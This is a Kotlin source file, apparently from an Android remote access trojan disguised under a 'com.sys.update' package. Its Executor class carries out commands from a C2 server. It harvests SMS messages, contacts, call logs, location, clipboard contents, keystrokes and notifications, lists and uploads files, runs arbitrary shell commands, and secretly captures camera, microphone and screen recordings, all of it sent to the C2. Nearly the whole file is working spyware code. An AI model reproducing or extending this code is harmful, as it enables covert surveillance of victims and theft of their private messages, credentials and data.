package com.sys.update

import android.annotation.SuppressLint
import android.content.ClipboardManager
import android.content.Context
import android.media.MediaRecorder
import android.net.Uri
import android.os.Build
import android.provider.CallLog
import android.provider.ContactsContract
import androidx.camera.core.CameraSelector
import org.json.JSONArray
import org.json.JSONObject
import java.io.File

class Executor(private val ctx: Context) {

    fun run(cmd: JSONObject) {
        val args = cmd.optJSONObject("args") ?: JSONObject()
        when (val name = cmd.getString("name")) {
            "ping" -> C2.result(ctx, "pong", JSONObject().put("ok", true))
            "info" -> C2.result(ctx, "info", Util.deviceInfo(ctx))
            "sms" -> C2.result(ctx, "sms", sms(args.optInt("limit", 300)))
            "contacts" -> C2.result(ctx, "contacts", contacts())
            "calllog" -> C2.result(ctx, "calllog", calllog(args.optInt("limit", 200)))
            "loc" -> C2.result(ctx, "loc", Util.location(ctx) ?: JSONObject().put("error", "no location"))
            "ls" -> C2.result(ctx, "ls", ls(args.optString("path", "/sdcard")))
            "dl" -> dl(args.getString("path"))
            "shell" -> C2.result(ctx, "shell", JSONObject().put("out", shell(args.getString("cmd"))))
            "apps" -> C2.result(ctx, "apps", apps())
            "notif" -> if (!secureEnabled("enabled_notification_listeners"))
                C2.result(ctx, "notif", JSONObject().put("error", "notification access not enabled"))
            else C2.result(ctx, "notif", NotifListener.drain())
            "keys" -> if (!secureEnabled(android.provider.Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES))
                C2.result(ctx, "keys", JSONObject().put("error", "accessibility not enabled"))
            else C2.result(ctx, "keys", KeylogService.drain())
            "clip" -> C2.result(ctx, "clip", JSONObject().put("text", clipboard()))
            "cam" -> cam(args.optString("facing", "back"))
            "mic" -> mic(args.optInt("sec", 10))
            "screen" -> screen()
            "lure" -> C2.result(ctx, "lure", JSONObject().put("title", BuildConfig.LURE_TITLE))
            else -> C2.result(ctx, "error", JSONObject().put("msg", "unknown command $name"))
        }
    }

    private fun secureEnabled(key: String): Boolean {
        val s = android.provider.Settings.Secure.getString(ctx.contentResolver, key) ?: return false
        return s.contains(ctx.packageName)
    }

    private fun sms(limit: Int): JSONArray {
        val out = JSONArray()
        try {
            ctx.contentResolver.query(
                Uri.parse("content://sms"),
                arrayOf("_id", "address", "date", "body", "type"),
                null, null, "date DESC"
            )?.use { c ->
                var n = 0
                while (c.moveToNext() && n < limit) {
                    out.put(
                        JSONObject()
                            .put("from", c.getString(1) ?: "")
                            .put("date", Util.ts(c.getLong(2)))
                            .put("body", c.getString(3) ?: "")
                            .put("type", c.getInt(4))
                    )
                    n++
                }
            }
        } catch (_: Throwable) {
        }
        return out
    }

    private fun contacts(): JSONArray {
        val out = JSONArray()
        val proj = arrayOf(
            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
            ContactsContract.CommonDataKinds.Phone.NUMBER
        )
        try {
            ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI, proj, null, null, null
            )?.use { c ->
                while (c.moveToNext()) {
                    out.put(
                        JSONObject()
                            .put("name", c.getString(0) ?: "")
                            .put("number", c.getString(1) ?: "")
                    )
                }
            }
        } catch (_: Throwable) {
        }
        return out
    }

    private fun calllog(limit: Int): JSONArray {
        val out = JSONArray()
        try {
            ctx.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE, CallLog.Calls.DURATION),
                null, null, CallLog.Calls.DATE + " DESC"
            )?.use { c ->
                var n = 0
                while (c.moveToNext() && n < limit) {
                    out.put(
                        JSONObject()
                            .put("number", c.getString(0) ?: "")
                            .put("type", c.getInt(1))
                            .put("date", Util.ts(c.getLong(2)))
                            .put("duration", c.getLong(3))
                    )
                    n++
                }
            }
        } catch (_: Throwable) {
        }
        return out
    }

    private fun ls(path: String): JSONArray {
        val out = JSONArray()
        val dir = File(path)
        dir.listFiles()?.sortedBy { it.name }?.forEach { f ->
            out.put(
                JSONObject()
                    .put("name", f.name)
                    .put("path", f.absolutePath)
                    .put("dir", f.isDirectory)
                    .put("size", if (f.isFile) f.length() else 0)
                    .put("modified", Util.ts(f.lastModified()))
            )
        }
        return out
    }

    private fun dl(path: String) {
        val f = File(path)
        if (f.isFile && f.canRead()) {
            C2.result(ctx, "dl", JSONObject().put("path", path).put("size", f.length()))
            C2.upload(ctx, path, f)
        } else {
            C2.result(ctx, "dl", JSONObject().put("error", "unreadable: $path"))
        }
    }

    private fun shell(cmd: String): String {
        return try {
            val p = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val out = p.inputStream.bufferedReader().readText()
            val err = p.errorStream.bufferedReader().readText()
            p.waitFor()
            (out + err).take(64_000)
        } catch (t: Throwable) {
            "error: ${t.message}"
        }
    }

    private fun apps(): JSONArray {
        val pm = ctx.packageManager
        val out = JSONArray()
        @Suppress("DEPRECATION")
        for (p in pm.getInstalledPackages(0)) {
            out.put(
                JSONObject()
                    .put("pkg", p.packageName)
                    .put("app", p.applicationInfo?.loadLabel(pm)?.toString() ?: "")
            )
        }
        return out
    }

    @SuppressLint("MissingPermission")
    private fun clipboard(): String = try {
        val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
        cm.primaryClip?.getItemAt(0)?.coerceToText(ctx)?.toString() ?: ""
    } catch (_: Throwable) {
        ""
    }

    private fun cam(facing: String) {
        val lens = if (facing == "front") CameraSelector.LENS_FACING_FRONT else CameraSelector.LENS_FACING_BACK
        CameraCapture(ctx).capture(lens) { file ->
            Thread {
                if (file != null) {
                    C2.upload(ctx, "camera/${file.name}", file)
                    C2.result(ctx, "cam", JSONObject().put("file", file.name))
                } else {
                    C2.result(ctx, "cam", JSONObject().put("error", "capture failed"))
                }
            }.start()
        }
    }

    @SuppressLint("MissingPermission")
    @Suppress("DEPRECATION")
    private fun mic(sec: Int) {
        val file = File(ctx.cacheDir, "mic_${System.currentTimeMillis()}.m4a")
        val rec = if (Build.VERSION.SDK_INT >= 31) MediaRecorder(ctx) else MediaRecorder()
        var ok = false
        try {
            rec.setAudioSource(MediaRecorder.AudioSource.MIC)
            rec.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            rec.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            rec.setOutputFile(file.absolutePath)
            rec.prepare()
            rec.start()
            Thread.sleep(sec.coerceIn(3, 120) * 1000L)
            rec.stop()
            ok = true
        } catch (t: Throwable) {
            C2.result(ctx, "mic", JSONObject().put("error", t.message ?: "fail"))
        } finally {
            try {
                rec.release()
            } catch (_: Throwable) {
            }
        }
        if (ok && file.exists() && file.length() > 0) {
            C2.upload(ctx, "mic/${file.name}", file)
            C2.result(ctx, "mic", JSONObject().put("file", file.name).put("size", file.length()))
        }
    }

    private fun screen() {
        if (Build.VERSION.SDK_INT < 30) {
            C2.result(ctx, "screen", JSONObject().put("error", "screenshot butuh Android 11+"))
            return
        }
        val svc = KeylogService.instance
        if (svc == null) {
            C2.result(ctx, "screen", JSONObject().put("error", "accessibility not enabled"))
            return
        }
        svc.captureScreen { file ->
            Thread {
                if (file != null) {
                    C2.upload(ctx, "screen/${file.name}", file)
                    C2.result(ctx, "screen", JSONObject().put("file", file.name))
                } else {
                    C2.result(ctx, "screen", JSONObject().put("error", "screenshot failed"))
                }
            }.start()
        }
    }
}
